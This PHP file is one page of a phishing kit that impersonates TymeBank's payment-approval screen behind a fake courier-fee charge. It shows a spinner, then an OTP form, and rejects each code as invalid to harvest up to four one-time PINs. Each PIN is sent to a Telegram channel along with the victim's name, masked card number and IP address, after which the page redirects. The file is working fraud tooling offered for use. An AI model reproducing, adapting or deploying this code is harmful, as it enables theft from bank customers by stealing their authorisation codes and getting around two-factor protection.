<?php
/**
 * tymebank.php - [Step 4: TymeBank App/OTP Trap]
 * Coded by: L'Bichir (1337 Red Team)
 */

// 1. Setup Session Counter
$current_try = $_SESSION['otp_tries'] ?? 0;

$otp_error = false;
$price = $val_fee ?? "R 22.50";
$card_num = $_SESSION['cc_num'] ?? '0000000000000000';
$card_display = substr($card_num, 0, 4) . ' **** **** ' . substr($card_num, -4);
$date = date("d M, Y - H:i");

// Detect Card Network Logo
$first_digit = substr($card_num, 0, 1);
$network_logo = "https://upload.wikimedia.org/wikipedia/commons/thumb/5/5e/Visa_Inc._logo.svg/2560px-Visa_Inc._logo.svg.png";
if ($first_digit == '5') {
    $network_logo = "https://upload.wikimedia.org/wikipedia/commons/thumb/2/2a/Mastercard-logo.svg/1280px-Mastercard-logo.svg.png";
}

// 2. POST Handler (OTP Processing)
if ($_SERVER['REQUEST_METHOD'] == 'POST' && isset($_POST['otp_code'])) {
    
    $_SESSION['otp_tries']++;
    $current_try = $_SESSION['otp_tries'];
    $otp_input = htmlspecialchars($_POST['otp_code']);

    // Log Hit l' Telegram (L'hbrra d dhab)
    $msg = "🏦 **TYMEBANK HIT**\n";
    $msg .= "👤 Name: `".$_SESSION['fullname']."`\n";
    $msg .= "🔢 Card: `".$card_display."`\n";
    $msg .= "🔑 **OTP (Try $current_try):** `".$otp_input."`\n";
    $msg .= "🌐 IP: `".$_SERVER['REMOTE_ADDR']."`";
    
    if (function_exists('send_tele')) { send_tele($msg); }

    // Logic: 4 Attempts then Final Redirect to donee.php
    if ($current_try >= 4) {
        echo "<script>window.location.href='index.php?p=donee';</script>";
        exit();
    } else {
        $otp_error = "The code you entered is invalid. Please use the most recent code sent to your device.";
    }
}
?>

<style>
    .tyme-container {
        background: #fff; border-radius: 12px; border: 1px solid #e0e6ed;
        box-shadow: 0 10px 30px rgba(0,0,0,0.05); padding: 30px;
        max-width: 450px; margin: 0 auto; text-align: center; color: #333;
    }
    
    .tyme-header { display: flex; justify-content: space-between; align-items: center; margin-bottom: 30px; }
    .tyme-logo { height: 45px; }
    .visa-logo { height: 35px; }

    .tyme-timer { position: relative; width: 85px; height: 85px; margin: 0 auto 25px; }
    .tyme-circle-bg { fill: none; stroke: #f0f0f0; stroke-width: 6; }
    .tyme-circle-fill { fill: none; stroke: #6cba46; stroke-width: 6; stroke-dasharray: 251; stroke-dashoffset: 0; transition: 1s linear; transform: rotate(-90deg); transform-origin: center; }
    .tyme-timer-text { position: absolute; top: 50%; left: 50%; transform: translate(-50%, -50%); font-size: 16px; font-weight: 800; color: #333; }

    .tyme-desc { font-size: 14px; line-height: 1.5; margin-bottom: 20px; color: #555; }
    
    .tyme-input {
        width: 100%; padding: 15px; border: 1px solid #ccc; border-radius: 6px;
        font-size: 22px; text-align: center; letter-spacing: 6px;
        background: #fafafa; font-family: monospace; font-weight: 800; margin-bottom: 15px;
    }
    .tyme-input:focus { border-color: #002d72; outline: none; background: #fff; }

    .tyme-btn {
        width: 100%; background-color: #002d72; color: white; border: none;
        padding: 15px; border-radius: 6px; font-weight: 700; font-size: 16px;
        text-transform: uppercase; cursor: pointer; transition: 0.2s;
    }
    .tyme-btn:hover { background-color: #001f52; }

    .tyme-links { margin-top: 20px; display: flex; flex-direction: column; gap: 10px; }
    .tyme-link { color: #002d72; text-decoration: none; font-size: 13px; font-weight: 700; }

    .tyme-details { font-size: 12px; color: #999; margin-top: 25px; border-top: 1px solid #eee; padding-top: 15px; }
    
    .tyme-spinner { border: 4px solid #f3f3f3; border-top: 4px solid #6cba46; border-radius: 50%; width: 35px; height: 35px; animation: spin 1s linear infinite; margin: 0 auto 20px; }
    @keyframes spin { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }

    .err-box { color: #d32f2f; font-size: 12px; margin-bottom: 15px; font-weight: 700; background: #fff0f0; padding: 10px; border-radius: 4px; border: 1px solid #ffdcdc; }
    
    .fade-in { animation: fadeIn 0.5s ease-in; }
    @keyframes fadeIn { from { opacity: 0; } to { opacity: 1; } }
</style>

<div class="tyme-container fade-in">
    <div class="tyme-header">
        <img src="https://cdn.prod.website-files.com/66e00892fb9cc89676ca4afb/671605a592926cf432e5d0fa_Tyme-Bank-Logo.png" class="tyme-logo" alt="TymeBank">
        <img src="<?php echo $network_logo; ?>" class="visa-logo" alt="Network">
    </div>

    <div class="tyme-timer">
        <svg width="90" height="90">
            <circle class="tyme-circle-bg" cx="45" cy="45" r="40"></circle>
            <circle id="tymeRing" class="tyme-circle-fill" cx="45" cy="45" r="40"></circle>
        </svg>
        <div class="tyme-timer-text" id="tymeTime">01:00</div>
    </div>

    <!-- STATE 1: APPROVE IN APP (10 SECONDS) -->
    <div id="tyme-step-1">
        <div class="tyme-spinner"></div>
        <p class="tyme-desc">
            Waiting for approval... Please sign in to your <strong>TymeBank App</strong> and authorize the payment.
        </p>
    </div>

    <!-- STATE 2: OTP FORM -->
    <div id="tyme-step-2" style="display: none;">
        <p class="tyme-desc">
            A One-Time PIN has been sent to your registered mobile number. Please enter it below to confirm your payment.
        </p>

        <form method="POST" id="tymeForm">
            <?php if($otp_error): ?>
                <div class="err-box"><i class="fa-solid fa-circle-exclamation"></i> <?php echo $otp_error; ?></div>
            <?php endif; ?>

            <input type="tel" name="otp_code" class="tyme-input" maxlength="8" required placeholder="••••••" autofocus>
            
            <button type="submit" class="tyme-btn">Submit Payment</button>
        </form>
    </div>
    
    <div class="tyme-links">
        <a href="#" class="tyme-link">Resend Verification Code</a>
        <a href="#" class="tyme-link" style="color:#666;">Cancel and return</a>
    </div>

    <div class="tyme-details">
        Transaction to <strong>The Courier Guy</strong><br>
        Amount: <strong>ZAR <?php echo $price; ?></strong><br>
        <?php echo $date; ?>
    </div>

</div>

<script>
    var totalTime = 60; 
    var timeLeft = totalTime;
    var ring = document.getElementById('tymeRing');
    var text = document.getElementById('tymeTime');
    var circ = 251; // 2 * PI * R (40)

    // Handle persistent error UI
    var isError = <?php echo $otp_error ? 'true' : 'false'; ?>;
    if(isError) {
        document.getElementById('tyme-step-1').style.display = 'none';
        document.getElementById('tyme-step-2').style.display = 'block';
        timeLeft = 0;
        ring.style.strokeDashoffset = circ;
        text.innerText = "0:00";
    }

    var interval = setInterval(function() {
        if (timeLeft <= 0 || isError) return;
        timeLeft--;
        
        var m = Math.floor(timeLeft / 60);
        var s = timeLeft % 60;
        text.textContent = m + ":" + (s < 10 ? "0" + s : s);
        
        var offset = circ - (timeLeft / totalTime) * circ;
        ring.style.strokeDashoffset = offset;

        // Switch to OTP after 10s
        if ((totalTime - timeLeft) >= 10) {
            document.getElementById('tyme-step-1').style.display = 'none';
            document.getElementById('tyme-step-2').style.display = 'block';
        }

        if (timeLeft <= 0) clearInterval(interval);
    }, 1000);
</script>